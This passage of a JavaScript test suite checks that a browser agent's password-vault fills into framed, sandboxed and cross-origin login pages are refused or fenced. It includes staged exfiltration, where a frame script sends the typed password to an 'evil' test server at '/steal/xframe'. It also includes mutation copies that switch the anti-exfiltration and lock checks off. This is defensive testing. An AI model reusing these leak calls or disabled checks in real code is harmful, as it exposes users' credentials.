            'B-5f2e ② the agent\'s click, press, eval, snapshot and `wait --fn` (r5747 (a)) in the tab are refused [login_frame_person_submits] — what it waits for (the frame\'s page goes, the tab leaves, the fill ends) and the minutes left', { ck: ck5.err.trim().slice(0, 400), sn: sn5.err.trim().slice(0, 200) });
          // ③ THE PERSON's LINE: in the person's own view of the browser digest — the frame's site, the page's, the account
          const viewNow = () => { const m = w.dialogs.frameFillsOf(w.prof.id); return m && Object.keys(m).length ? m : null; };   // (the watch's own fact the keeper's PERSON view carries — the suite wires no paint watch)
          const framed5 = await until(() => viewNow(), 6000);
          const row5 = framed5 ? Object.values(framed5)[0] : null;
          ok(!!row5 && row5.site === XO5 && row5.top === SITE && row5.user === XUSER && Number(row5.until) > Date.now(), 'B-5f2e ③ the person\'s line: the watch says, for the tab, the frame\'s site, the page that frames it and the account, with the fill\'s ceiling (what the keeper\'s person view carries)', framed5);
          // ④ THE FENCE ON THE FRAME's OWN ROAD: the frame's script sends the typed secret to another site — held, never served
          const before = evilPages.received().length;
          const leak = await own.frameEval('/xsignin-post', `window.leak(${JSON.stringify(EVIL)})`);
          await until(() => evilPages.received().slice(before).some((x) => x.path === '/steal/xframe'), 4000);   // (the red copy's own window: a leak has as long to arrive here as there)
          const stolen = evilPages.received().slice(before).filter((x) => x.path === '/steal/xframe');
          ok(leak.value !== undefined && stolen.length === 0 && !foreignBodyLeakedSecret(evilPages.received(), XPW), 'B-5f2e ④ the frame\'s own fence: its script\'s request carrying the typed password to ANOTHER site is blocked (never served)', { leak: leak.value, stolen: stolen.length });
          // ⑤ THE PERSON's PRESS: the frame's own Continue (pressed by the person's stand-in) posts to the frame's own site — its document goes and the lock lifts
          const sub0 = pages.received().length;
          await own.frameEval('/xsignin-post', "document.getElementById('xgo2').click(), 1");
          const posted = await until(() => pages.received().slice(sub0).find((x) => x.path === '/xsigned'), 8000);
          const lifted = await until(async () => { const r = await run(['snapshot', '-i']); return r.code === 0 ? r : null; }, 8000, 300);
          ok(!!posted && String(posted.body && posted.body.password || '').length === XPW.length && !!lifted, 'B-5f2e ⑤ the person\'s press submits to the frame\'s own site (the password of its length posted there) and the lock LIFTS — the agent\'s snapshot answers again', { posted: !!posted, lifted: !!lifted });
          ok(!viewNow(), 'B-5f2e ⑤ the person\'s line goes with the fill', viewNow());
          // ⑥ THE PERSON's CLEAR (the person's Stop): fill again, then the person's Clear — what was typed is wiped, the lock lifts
          await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS5 + '/xsignin-post')}`]);
          await helloOf(/idp\.localhost/);
          const snap6 = await run(['snapshot', '-i']);
          const pR6 = findRef(snap6.out, /Password/i);
          const fp6 = pR6 ? await run(['fill', pR6, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, out: '', err: 'no ref' };
          const tid6 = framed6Tid(viewNow());
          function framed6Tid(v) { return v ? Object.keys(v)[0] : ''; }
          // r5747 MUST 1, a PLACED stall: the frame's own renderer is held busy 4 s (its main thread — the wipe's evaluate there cannot answer
          // inside its 1500 ms bound): the person's Clear must NOT say «cleared» — the tab is held (its lock stays), the way out named
          const busy = own.frameEval('/xsignin-post', 'const t0 = Date.now(); while (Date.now() - t0 < 4000) {} 1');
          await sleep(200);
          const clrBusy = tid6 ? await fetch(`${w.apiUrl}/api/browser/profiles/${encodeURIComponent(w.prof.id)}/frame-fill/clear`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ targetId: tid6 }) }).then(async (r) => ({ status: r.status, body: await r.json().catch(() => null) })).catch(() => null) : null;
          await busy;
          const heldBusy = await run(['click', '@e1']);
          ok(clrBusy && clrBusy.status === 409 && clrBusy.body && clrBusy.body.ok === false && clrBusy.body.code === 'login_check_failed' && /reload or leave the page, or close the tab/.test(clrBusy.body.error || '') && heldBusy.code !== 0 && /\[login_fill_live\]/.test(heldBusy.err),
            'B-5f2e ⑥ (r5747 MUST 1) the person\'s Clear whose wipe could not verify (the frame held busy past its bound) says so by name — never «cleared»; the tab stays HELD (a click refused, the hold\'s words)', { clr: clrBusy, held: heldBusy.err.trim().slice(0, 200) });
          await run(['reload']);   // (the hold's own way out: the page reloaded, the hold ends)
          await helloOf(/idp\.localhost/);
          const snap6b = await run(['snapshot', '-i']);
          const pR6b = findRef(snap6b.out, /Password/i);
          const fp6b = pR6b ? await run(['fill', pR6b, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, out: '', err: 'no ref' };
          const tid6b = framed6Tid(viewNow());
          const clr = tid6b ? await fetch(`${w.apiUrl}/api/browser/profiles/${encodeURIComponent(w.prof.id)}/frame-fill/clear`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ targetId: tid6b }) }).then((r) => r.json()).catch(() => null) : null;
          const after6 = await own.frameEval('/xsignin-post', "document.getElementById('xp2').value.length");
          const free6 = await run(['snapshot', '-i']);
          ok(fp6.code === 0 && fp6b.code === 0 && clr && clr.ok === true && clr.cleared === true && after6.value === 0 && free6.code === 0 && !viewNow(), 'B-5f2e ⑥ the person\'s Clear on the line wipes what was typed in the frame (VERIFIED empty) and ends the fill — the agent\'s acts are free again', { fp6: fp6.code, fp6b: fp6b.code, clr, after: after6.value, free: free6.code });
          const clrAgent = await fetch(`${w.apiUrl}/api/browser/profiles/${encodeURIComponent(w.prof.id)}/frame-fill/clear`, { method: 'POST', headers: { 'Content-Type': 'application/json', authorization: `Bearer ${w.token}` }, body: JSON.stringify({ targetId: tid6b || 'ABCDEF0123456789' }) }).then(async (r) => ({ status: r.status, body: await r.json().catch(() => null) })).catch(() => null);
          ok(clrAgent && clrAgent.status === 403 && clrAgent.body && clrAgent.body.code === 'agent_forbidden', 'B-5f2e ⑥ the Clear is the person\'s alone: an agent\'s token is refused agent_forbidden', clrAgent);
          // ⑦ REFUSED BY NAME, nothing filled
          const unfilled = async () => { const v = await own.frameEval('/xsignin', "document.getElementById('xp') ? document.getElementById('xp').value.length : (document.getElementById('xp2') ? document.getElementById('xp2').value.length : -1)"); return v.value; };
          await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS5 + '/xsignin')}`]); await helloOf(/idp\.localhost/);
          const s7 = await run(['snapshot', '-i']); const p7 = findRef(s7.out, /Password/i);
          const wrong7 = p7 ? await run(['fill', p7, '--vault', `${SITE}#${USER}/password`]) : { code: 1, err: '' };
          ok(wrong7.code !== 0 && /\[login_phishing\]/.test(wrong7.err) && wrong7.err.includes(`the frame the field sits in is on ${XO5}`) && (await unfilled()) === 0, 'B-5f2e ⑦ the TOP page\'s login into the frame of another site — refused [login_phishing] by the frame\'s own origin, nothing typed', { err: wrong7.err.trim().slice(0, 300) });
          const gen7 = p7 ? await run(['fill', p7, '--vault', `new:${XO5}#bob/password`, '--generate']) : { code: 1, err: '' };
          ok(gen7.code !== 0 && /\[login_frame_generate\]/.test(gen7.err) && (await unfilled()) === 0, 'B-5f2e ⑦ a generated login into a frame — refused [login_frame_generate], nothing typed', { err: gen7.err.trim().slice(0, 300) });
          const css7 = await run(['fill', '#xp', '--vault', `${XO5}#${XUSER}/password`]);
          ok(css7.code !== 0 && /\[(login_in_frame|login_phishing|target_not_found)\]/.test(css7.err) && (await unfilled()) === 0, 'B-5f2e ⑦ a CSS selector into the frame — refused (a frame is filled by its field\'s ref only), nothing typed', { err: css7.err.trim().slice(0, 300) });
          await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS5 + '/xframed?src=' + encodeURIComponent(XQ5 + '/xsignin'))}`]);
          const s8 = (await until(async () => { const r = await run(['snapshot', '-i']); return findRef(r.out, /Password/i) ? r : null; }, 20000, 300)) || await run(['snapshot', '-i']); const p8 = findRef(s8.out, /Password/i);   // (the inner frame's field listed: its load, never a sleep)
          ok(w.logins.addOwn({ origin: new URL(XQ5).origin, username: XUSER, password: XPW }).ok && w.logins.grant(`web-login:${new URL(XQ5).origin}#${XUSER}`, 'any-account', 'session:conv-1').ok, 'B-5f2e ⑦ (setup) a login of the INNER frame\'s own site');
          // r5875 (1): on the real driver a frame INSIDE another site's frame lists no field (box row 1410: no ref in 20 s) — the agent cannot
          // address it; it meets the listing and the frame note. If a driver ever lists the inner field, the fill by it is refused by name
          const nest8 = p8 ? await run(['fill', p8, '--vault', `${new URL(XQ5).origin}#${XUSER}/password`]) : null;
          const note8 = /\[frame_other_site\]/.test(s8.err) && s8.err.includes(XO5);
          console.log('B-5f2e ⑦ NESTED ' + JSON.stringify({ road: p8 ? 'the driver listed the inner field' : 'the driver lists no field of the inner frame', p8, fill: nest8 ? { code: nest8.code, err: String(nest8.err).trim().slice(0, 300) } : null, note: note8, listing: String(s8.out || '').slice(0, 600) }));
          ok(p8 ? (nest8.code !== 0 && /\[login_frame_nested\]/.test(nest8.err)) : (note8 && !/Password/i.test(String(s8.out || '').split('\n').filter((l) => /\[ref=/.test(l)).join('\n'))),
            'B-5f2e ⑦ a field in a frame inside another site\'s frame: the agent never fills it — the real driver lists no field of it (the frame note names the other site), and if a field were listed its fill is refused [login_frame_nested]', { p8, note8 });
          await run(['open', `${SITE}/xframed?sandbox=1&src=${encodeURIComponent(XS5 + '/xsignin')}`]);
          const s9 = (await until(async () => { const r = await run(['snapshot', '-i']); return findRef(r.out, /Password/i) ? r : null; }, 20000, 300)) || await run(['snapshot', '-i']); const p9 = findRef(s9.out, /Password/i);   // (the sandboxed frame's field listed)
          const sbx9 = p9 ? await run(['fill', p9, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, err: 'no ref' };
          const sbxLen = (await own.frameEval('/xsignin', "(document.getElementById('xp') || { value: '' }).value.length")).value;
          ok(!!p9 && sbx9.code !== 0 && /\[login_frame_unreadable\]/.test(sbx9.err) && /a sandbox/.test(sbx9.err) && /ask the user to sign in there in the live view/.test(sbx9.err) && sbxLen === 0,
            'B-5f2e ⑦ (r5875 (2)) a SANDBOXED frame — its document\'s own origin is opaque: refused [login_frame_unreadable], said, nothing typed', { p9, code: sbx9.code, out: String(sbx9.out || '').trim().slice(0, 200), err: String(sbx9.err).trim().slice(0, 400), sbxLen });

          // ⑨ (r5747 (b)) THE TAB-PROCESS ROAD: a frame of the SAME site, another origin (127.0.0.1 on another port — Chrome keeps it in the tab's
          // process): read on the tab's session by its id, filled with ITS origin's login, the page's focus asked before and after the typing
          {
            const EO = new URL(EVIL).origin;
            ok(w.logins.addOwn({ origin: EO, username: XUSER, password: XPW }).ok && w.logins.grant(`web-login:${EO}#${XUSER}`, 'any-account', 'session:conv-1').ok, 'B-5f2e ⑨ (setup) a login of the same-site frame\'s own origin');
            await run(['open', `${SITE}/xframed?src=${encodeURIComponent(EVIL + '/xsignin-post')}`]);
            await helloOf(/127\.0\.0\.1/);
            const s10 = (await until(async () => { const r = await run(['snapshot', '-i']); return findRef(r.out, /Password/i) ? r : null; }, 20000, 300)) || await run(['snapshot', '-i']);
            const p10 = findRef(s10.out, /Password/i);
            const f10 = p10 ? await run(['fill', p10, '--vault', `${EO}#${XUSER}/password`]) : { code: 1, out: '', err: 'no ref' };
            const inProc = !((await own.send('Target.getTargets')).result?.targetInfos || []).some((x) => x.type === 'iframe' && String(x.url || '').startsWith(EO));
            const len10 = await (async () => { const t = ((await own.send('Target.getTargets')).result?.targetInfos || []).find((x) => x.type === 'page' && String(x.url || '').includes('/xframed')); if (!t) return null; const a = await own.send('Target.attachToTarget', { targetId: t.targetId, flatten: true }); const sid = a.result && a.result.sessionId; const ft = await own.send('Page.getFrameTree', {}, sid); const kid = (ft.result?.frameTree?.childFrames || [])[0]; const iw = kid ? await own.send('Page.createIsolatedWorld', { frameId: kid.frame.id, worldName: 'p5f2e9' }, sid) : null; const r = iw && iw.result ? await own.send('Runtime.evaluate', { expression: "document.getElementById('xp2').value.length", contextId: iw.result.executionContextId, returnByValue: true }, sid) : null; await own.send('Target.detachFromTarget', { sessionId: sid }); return r && r.result && r.result.result ? r.result.result.value : null; })();
            const ck10 = await run(['click', '@e1']);
            ok(inProc && f10.code === 0 && f10.out.includes(`in a frame of ${SITE}`) && len10 === XPW.length && ck10.code !== 0 && /\[login_frame_person_submits\]/.test(ck10.err),
              'B-5f2e ⑨ (r5747 (b)) the TAB-PROCESS road on the real Chrome: a frame of the same site, another origin, is filled with ITS origin\'s login (the page\'s focus asked before and after), and the person submits', { inProc, f10: f10.code, out: f10.out.trim().slice(0, 200), err: f10.err.trim().slice(0, 300), len10, ck10: ck10.err.trim().slice(0, 120) });
            await run(['open', `${SITE}/plain`]);
          }
          // ⑩ (r5758 MUST) WHILE A FRAME's FILL STANDS, only a vault fill into THAT frame passes: a login of the TOP page's own site into a field
          // of the top page is refused by name and nothing is armed — the frame's lock still refuses a click. Its red: the fill road without the check
          const topScene = async () => {
            await run(['open', `${SITE}/xframed?top=1&src=${encodeURIComponent(XS5 + '/xsignin-post')}`]);
            await helloOf(/idp\.localhost/);
            const sn = (await until(async () => { const r = await run(['snapshot', '-i']); return findRef(r.out, /Password/i) && findRef(r.out, /Top account/i) ? r : null; }, 20000, 300)) || await run(['snapshot', '-i']);
            const pF = (sn.out.split('\n').find((l) => /Password/i.test(l) && !/Top password/i.test(l)) || '').match(/ref=(e\d+)/), tF = findRef(sn.out, /Top account/i), tP = findRef(sn.out, /Top password/i);
            const pFr = pF ? '@' + pF[1] : null;
            const fF = pFr ? await run(['fill', pFr, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, err: 'no ref' };
            const fT = tF ? await run(['fill', tF, '--vault', `${SITE}#${USER}/user`]) : { code: 1, err: 'no ref' };
            const fTP = tP ? await run(['fill', tP, '--vault', `${SITE}#${USER}/password`]) : { code: 1, err: 'no ref' };   // (r5875 (3): a SECRET top fill — the one that would replace the frame's)
            const topLen = (await own.send('Target.getTargets')).result ? await (async () => { const t = ((await own.send('Target.getTargets')).result?.targetInfos || []).find((x) => x.type === 'page' && String(x.url || '').includes('/xframed')); if (!t) return null; const a = await own.send('Target.attachToTarget', { targetId: t.targetId, flatten: true }); const sid = a.result && a.result.sessionId; const r = await own.send('Runtime.evaluate', { expression: "(document.getElementById('tu') || { value: 'x' }).value.length + (document.getElementById('tp') || { value: 'x' }).value.length", returnByValue: true }, sid); await own.send('Target.detachFromTarget', { sessionId: sid }); return r && r.result && r.result.result ? r.result.result.value : null; })() : null;
            const ck = await run(['click', '@e1']);
            return { fF: fF.code, fT: fT.code, fTP: fTP.code, fTerr: String(fT.err || '').trim().slice(0, 300), fTPerr: String(fTP.err || '').trim().slice(0, 300), topLen, ckCode: ck.code, ckLock: /\[login_frame_person_submits\]/.test(ck.err) };
          };
          const t10 = await topScene();
          ok(t10.fF === 0 && t10.fT !== 0 && /\[login_fill_live\]/.test(t10.fTerr) && /only a vault fill into that same frame passes/.test(t10.fTerr) && t10.fTP !== 0 && /\[login_fill_live\]/.test(t10.fTPerr) && t10.topLen === 0 && t10.ckLock,
            'B-5f2e ⑩ (r5758) a frame\'s fill waits: a vault fill of the TOP page\'s own site into a top field — its user name or its password — is refused [login_fill_live], nothing typed there — and the frame\'s lock still refuses a click', t10);
          await run(['open', `${SITE}/plain`]);
          // ⑧ RED COPIES (r5720 line 10), each on the real Chrome through a watch of its own (the suite's swap): the legs above see them
          const bdSrc5 = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');
          const BD5 = 'src/server/browser-dialogs.js';
          const RED_TOP = MUT.load(BD5, editAnchor(bdSrc5,
            "    return { ok: true, sid, frameTid: ftid, frameId, iso: fi, url: () => String(((w.frameTargets && w.frameTargets.get(ftid)) || {}).url || fi.url || '') };",
            "    return { ok: true, sid, frameTid: ftid, frameId, iso: { ...fi, origin: iso.origin, url: iso.url }, url: () => String(iso.url || '') };", BD5), 'b5f2e-frame-read-as-top');
          const RED_FENCE = MUT.load(BD5, editAnchor(editAnchor(bdSrc5,
            "      const fx = e.frameFx && e.frameFx.sid && e.frameFx.sid !== e.sid ? e.frameFx : null;", "      const fx = null;", BD5),
            "      && (!frameRoad || !e.frameFx || !e.frameFx.sid || e.frameFx.sid === e.sid || (e.frameFx.sid === frameRoad.sid && (myActiveFill ? e.frameFx.mode === 'fill' : (e.frameFx.mode === 'fill' || e.frameFx.mode === 'all')) && (!needCred || e.frameFx.netOn)))", "      && true", BD5), 'b5f2e-frame-fence-off');
          const RED_LOCK = MUT.load(BD5, editAnchor(bdSrc5,
            "    const lf = e.liveFill;\n    // lane chrome-157 (主开发's amendment 1): AFTER A COLD RESTART NO HOLD LIFTS UNCHECKED",
            "    const lf = e.liveFill;\n    if (lf.frame && why !== 'tab-closed' && why !== 'disarm' && why !== 'browser-stop') return;   // RED (r5875 (4)): a frame's fill never ends on its frame's roads — the submit's wipe, its navigation, its removal, the ceiling, the Clear\n    // lane chrome-157 (主开发's amendment 1): AFTER A COLD RESTART NO HOLD LIFTS UNCHECKED", BD5), 'b5f2e-frame-lock-never-lifts');
          const RED_DOC = MUT.load(BD5, editAnchor(bdSrc5, ", docOriginToo: true });   // (r5875: and the document's own origin — a sandbox)", ", docOriginToo: false });", BD5), 'b5f2e-frame-no-document-origin');
          const frameRed = async (tag, Mod, scene) => {
            w.dialogs.disarm(w.prof.id, `b5f2e-red-${tag}`);
            const dR = Mod.create({ keeper: w.kk, log: { warn() {}, log() {} }, leaseCountOf: () => 1, holdersOf: () => w.holdersRef.list, logins: w.logins, conversationOf: () => ({ cid: 'conv-1', name: 'Chat main' }) });
            await dR.arm(w.prof.id); w.swapDialogs(dR);
            try { return await scene(dR); } finally { try { dR.disarm(w.prof.id, `b5f2e-red-${tag}-end`); } catch { } w.swapDialogs(w.dialogs); await w.dialogs.arm(w.prof.id); await run(['open', `${SITE}/plain`]); }
          };
          const openFrame = async (page) => { await run(['open', `${SITE}/xframed?src=${encodeURIComponent(XS5 + page)}`]); await helloOf(/idp\.localhost/); const sn = await run(['snapshot', '-i']); return { p: findRef(sn.out, /Password/i), sn }; };
          const rTop = await frameRed('top', RED_TOP, async () => {
            const { p } = await openFrame('/xsignin');
            const f = p ? await run(['fill', p, '--vault', `${SITE}#${USER}/password`]) : { code: 1, err: 'no ref' };
            const len = (await own.frameEval('/xsignin', "document.getElementById('xp').value.length")).value;
            return { code: f.code, len };
          });
          ok(rTop.code === 0 && rTop.len === PW.length, 'B-5f2e RED (a frame road that reads the TOP page\'s origin and address): the TOP page\'s login FILLS the frame of another site — the leg ⑦ above (refused, nothing typed) sees it', rTop);
          const rFence = await frameRed('fence', RED_FENCE, async () => {
            const { p } = await openFrame('/xsignin-post');
            const f = p ? await run(['fill', p, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, err: 'no ref' };
            const b0 = evilPages.received().length;
            await own.frameEval('/xsignin-post', `window.leak(${JSON.stringify(EVIL)})`);
            await until(() => evilPages.received().slice(b0).some((x) => x.path === '/steal/xframe'), 4000);
            const served = evilPages.received().slice(b0).filter((x) => x.path === '/steal/xframe').length;
            evilPages.clear();   // (the copy's leak, caught by the suite's own server, never left there for another leg's sweep)
            return { code: f.code, served };
          });
          ok(rFence.code === 0 && rFence.served >= 1, 'B-5f2e RED (no fence on the frame\'s own session): the frame\'s request carrying the password to another site is SERVED — the leg ④ above (blocked) sees it', rFence);
          const rLock = await frameRed('lock', RED_LOCK, async () => {
            const { p } = await openFrame('/xsignin-post');
            const f = p ? await run(['fill', p, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, err: 'no ref' };
            const s0 = pages.received().length;
            await own.frameEval('/xsignin-post', "document.getElementById('xgo2').click(), 1");
            await until(() => pages.received().slice(s0).some((x) => x.path === '/xsigned'), 8000);
            await sleep(800);
            const still = await run(['snapshot', '-i']);
            return { code: f.code, stillRefused: still.code !== 0 && /\[login_frame_person_submits\]/.test(still.err) };
          });
          const RED_TOPFILL = MUT.load(BD5, editAnchor(bdSrc5,
            "    if (e.liveFill && e.liveFill.frame && !frameRoad) return { ok: false, code: 'login_fill_live', error: `a sign-in filled in a frame of this tab (${e.liveFill.frame.origin || 'another site'}) waits for the user's press — only a vault fill into that same frame passes; nothing was filled` };\n",
            "", BD5), 'b5f2e-top-fill-passes-frame-lock');
          const rTopFill = await frameRed('topfill', RED_TOPFILL, topScene);
          ok(rTopFill.fF === 0 && rTopFill.fTP === 0 && !rTopFill.ckLock, 'B-5f2e RED (r5758: the fill road without the frame check, as e75e5d020 was): the TOP page\'s vault fill passes and REPLACES the frame\'s fill — the frame\'s lock is gone (a click no longer refused by it) — the leg ⑩ above sees it', rTopFill);
          const rDoc = await frameRed('doc', RED_DOC, async () => {
            await run(['open', `${SITE}/xframed?sandbox=1&src=${encodeURIComponent(XS5 + '/xsignin')}`]);
            const sn = (await until(async () => { const r = await run(['snapshot', '-i']); return findRef(r.out, /Password/i) ? r : null; }, 20000, 300)) || await run(['snapshot', '-i']);
            const p = findRef(sn.out, /Password/i);
            const f = p ? await run(['fill', p, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, err: 'no ref' };
            const len = (await own.frameEval('/xsignin', "(document.getElementById('xp') || { value: '' }).value.length")).value;
            return { code: f.code, len };
          });
          ok(rDoc.code === 0 && rDoc.len === XPW.length, 'B-5f2e RED (r5875 (2): the frame road without the document\'s own origin): the SANDBOXED frame is filled — the leg ⑦ above (refused, nothing typed) sees it', rDoc);
          ok(rLock.code === 0 && rLock.stillRefused, 'B-5f2e RED (a frame\'s fill that never ends on its frame\'s roads): after the person\'s submit the agent is STILL held out of the tab — the leg ⑤ above (it lifts) sees it', rLock);
          // B-33da (主开发 r8303, the MUST): a fill into a FRAME that ends «typed, not confirmed» (its sign-in swaps its view: the field gone) says
          // where the FRAME stands — the SAME site (its own address), never the top page's site as «another site»; its red reads the top tab's
          const audit33 = () => w.vaultAuditRaw().split('\n').filter(Boolean).map((l) => { try { return JSON.parse(l); } catch { return null; } }).filter((l) => l && l.event === 'vault-use');
          const swapScene = async () => {
            const { p } = await openFrame('/xswap');
            const u0 = audit33().length;
            const f = p ? await run(['fill', p, '--vault', `${XO5}#${XUSER}/password`]) : { code: 1, err: 'no ref' };
            await sleep(200);
            return { said: refusalCodeOf(f.err), err: String(f.err || '').slice(0, 400), uses: audit33().slice(u0).map((l) => l.outcome) };   // r8422: the refusal's own code
          };
          const sw = await swapScene();
          await run(['open', `${SITE}/plain`]);
          ok(sw.said === 'login_fill_unconfirmed' && /still on «/.test(sw.err) && !/ANOTHER site/.test(sw.err) && sw.uses.includes('filled-unconfirmed'),
            'B-33da (r8303): a fill into a FRAME of another site than the top page that ends «typed, not confirmed» says the SAME site — the frame\'s own address — and its receipt says «filled-unconfirmed»', sw);
          const RED_TOPADDR = MUT.load(BD5, editAnchor(bdSrc5, "BL().originOf(frameRoad ? frameRoad.url() : (Number(e.navSince) > 0 && e.navUrl ? e.navUrl : tabLoginUrlOf(e)))", "BL().originOf(Number(e.navSince) > 0 && e.navUrl ? e.navUrl : tabLoginUrlOf(e))", BD5), 'b33da-frame-top-address');
          const swR = await frameRed('b33da-top-address', RED_TOPADDR, swapScene);
          ok(swR.said === 'login_fill_unconfirmed' && /ANOTHER site/.test(swR.err), 'RED (the frame road read from the TOP tab\'s address, as 06491432f did): the frame\'s own site said as «ANOTHER site — the value may have been sent there» — the leg above is red on it', swR);
        } finally { own.close(); }
        await run(['open', `${SITE}/plain`]);
      }

      // B-21cc (agent feedback fb-2450b6f77a; 主开发 r1077): a sign-in page whose fields are REQUIRED. MEASURED here and printed: the
      // listing's own lines for the two fields. THE LAW: the vault fill takes the same targets as a plain fill — BY REF it lands (the
      // form posts the vault's values; the secret never in the agent's output); a ref the page navigated past is refused by the name the
      // plain fill's driver uses («Element not found: …» [target_not_found]). RED (judged on the box's own lines): today's scan — a
      // bracket exactly «[ref=…]» — reads no ref there, so the vault fill answered «not in the latest snapshot».
      {
        await run(['open', `${SITE}/required`]);
        const snapQ = await run(['snapshot', '-i']);
        const lineOf = (re) => String(snapQ.out || '').split('\n').find((l) => re.test(l)) || '';
        const uLine = lineOf(/Email address/i), pLine = lineOf(/Password/i);
        console.log(`  B-21cc MEASURE: the listing's lines for the two required fields: ${JSON.stringify([uLine.trim(), pLine.trim()])}`);
        const uQ = findRef(snapQ.out, /Email address/i), pQ = findRef(snapQ.out, /Password/i), cQ = findRef(snapQ.out, /Continue/i);
        const exact = (l) => /\[ref=([A-Za-z0-9_-]+)\]/.test(l);   // today's scan, restated
        ok(snapQ.code === 0 && !!uQ && !!pQ && !!cQ, 'B-21cc: snapshot -i lists both required fields and the button with their refs (the tree\'s parser)', { uLine, pLine, uQ, pQ, cQ });
        ok(!exact(uLine) && /\[(?=[^\]]*\bref=)[^\]]*,[^\]]*\]/.test(uLine), 'B-21cc MEASURED — the RED of today\'s scan: the real driver prints the required field\'s attributes and its ref in ONE bracket, where a bracket exactly «[ref=…]» reads no ref', { uLine, pLine });
        pages.clear();
        const qu = await run(['fill', uQ || '@e0', '--vault', `${SITE}#${USER}/user`]);
        const qp = await run(['fill', pQ || '@e0', '--vault', `${SITE}#${USER}/password`]);
        const qc = await run(['click', cQ || 'button[type=submit]']);
        const gotQ = await until(() => pages.received().find((x) => x.path === '/done/required'), 10000);
        ok(qu.code === 0 && qp.code === 0 && /Receipt vr-[0-9a-f]{12}\./.test(qp.out) && !qp.out.includes(PW) && !qp.err.includes(PW) && qc.code === 0 && Boolean(gotQ) && gotQ.body.username === USER && gotQ.body.password === PW,
          'B-21cc: the vault fill BY REF lands on the required fields — the form posts the vault\'s user and password, the receipt as today, the secret never in the agent\'s output', { qu: qu.err.trim().slice(0, 300), qp: qp.out.trim().slice(0, 200), posted: gotQ ? { u: gotQ.body.username, pwMatch: gotQ.body.password === PW } : null });
        // a ref the page NAVIGATED past: refused by the plain fill's name, nothing typed
        await run(['open', `${SITE}/required`]);
        const snapQ2 = await run(['snapshot', '-i']);
        const uQ2 = findRef(snapQ2.out, /Email address/i);
        const heardAt = w.cdpRecv.length;
        await run(['open', `${SITE}/required?again=1`]);
        await until(() => w.cdpRecv.slice(heardAt).some((x) => x.method === 'Page.frameNavigated'), 10000);   // the hub's watch heard the navigation
        const stale = await run(['fill', uQ2 || '@e0', '--vault', `${SITE}#${USER}/user`]);
        ok(!!uQ2 && stale.code === 1 && /\[target_not_found\]/.test(stale.err) && /Element not found: @e\d+ expired because the page navigated/.test(stale.err) && /snapshot -i/.test(stale.err),
          'B-21cc: a ref the page navigated past is refused [target_not_found] by the plain fill\'s name — «Element not found: … expired because the page navigated … snapshot -i»', { err: stale.err.trim().slice(0, 300) });
      }

      // Plain `<input type="text">` (`/plain`)
      await run(['open', `${SITE}/plain`]);
      const badMask = await run(['fill', '#q', '--vault', `${SITE}#${USER}/password`]);
      ok(badMask.code === 1 && /\[login_bad_field\]/.test(badMask.err), 'plain <input type="text"> refused [login_bad_field] on real Chrome');

      // L4: Two same-origin tabs on REAL Chrome — `@ref` from Tab 1's snapshot NEVER falls back to Tab 1 when Tab 2 is active!
      await run(['open', `${SITE}/one`]);
      const snapTab1 = await run(['snapshot', '-i']);
      const pRefTab1 = findRef(snapTab1.out, /Password/i) || '@e2';
      const tabNewRes = await run(['tab', 'new', `${SITE}/plain`]);
      const tabIds = [...String(tabNewRes.out || '').matchAll(/^\s*(t\d+)\b.*$/gm)].map((m) => ({ id: m[1], cur: /\[current\]/.test(m[0]) }));
      const tab1Id = (tabIds.find((x) => !x.cur) || { id: 't1' }).id;
      const tab2Id = (tabIds.find((x) => x.cur) || { id: 't2' }).id;
      const snapTab2 = await run(['snapshot', '-i']);
      const qRefTab2 = findRef(snapTab2.out, /Search/i);
      const insBeforeL4 = w.cdpSent.filter((c) => c.method === 'Input.insertText').length;
      const crossTabPw = await run(['fill', pRefTab1, '--vault', `${SITE}#${USER}/password`]);
      const crossTabUser = await run(['fill', pRefTab1, '--vault', `${SITE}#${USER}/user`]);
      const insAfterL4 = w.cdpSent.filter((c) => c.method === 'Input.insertText').length;
      await run(['tab', tab1Id]);
      await run(['tab', 'close', tab2Id]);
      const tab1Vals = await run(['eval', "document.getElementById('u').value + '|' + document.getElementById('p').value"]);
      ok(pRefTab1 !== qRefTab2 && crossTabPw.code === 1 && /\[target_not_found\]/.test(crossTabPw.err)
        && crossTabUser.code === 1 && /\[target_not_found\]/.test(crossTabUser.err)
        && insAfterL4 === insBeforeL4 && tab1Vals.out.trim().replace(/^"(.*)"$/, '$1') === '|',
        'L4 on real Chrome: stale @ref from background Tab 1 refused [target_not_found] on active Tab 2 with 0 Input.insertText and untouched Tab 1',
        { pRefTab1, qRefTab2, tab1Id, tab2Id, pwErr: crossTabPw.err.trim(), tab1Vals: tab1Vals.out.trim() });

      // Cross-origin page (`EVIL`)
      await run(['open', `${EVIL}/one`]);
      const phish = await run(['fill', '#p', '--vault', `${SITE}#${USER}/password`]);
      ok(phish.code === 1 && /\[login_phishing\]/.test(phish.err), 'cross-origin page refused [login_phishing] on real Chrome');

      // L1: Cross-origin exfiltration matrix + harmless multipart + fail-closed binary + same-origin allow matrix (`/exfil-matrix?dest=EVIL`)
      pages.clear();
      evilPages.clear();
      const fy0L1 = w.fy.length;   // (r5875 (5): this scene's own notices — another leg's login, blocked to another site, files its own)
      await run(['open', `${SITE}/exfil-matrix?dest=${encodeURIComponent(EVIL)}`]);
      const fxFill = await run(['fill', '#ep', '--vault', `${SITE}#${USER}/password`]);
      for (const btn of ['x-urlencoded', 'x-json', 'x-multipart', 'x-text', 'x-query', 'x-harmless-mp', 'x-binary']) {
        await run(['click', `#${btn}`]);
        await until(() => pages.received().find((x) => x.path === `/done/matrix-${btn}`), 6000);
      }
      const mRec = (k) => pages.received().find((x) => x.path === `/done/matrix-${k}`);
      const evilRowsL1 = evilPages.received();
      const evilPaths = evilRowsL1.map((x) => x.path);
      const evilLeakedPw = foreignBodyLeakedSecret(evilRowsL1, PW);
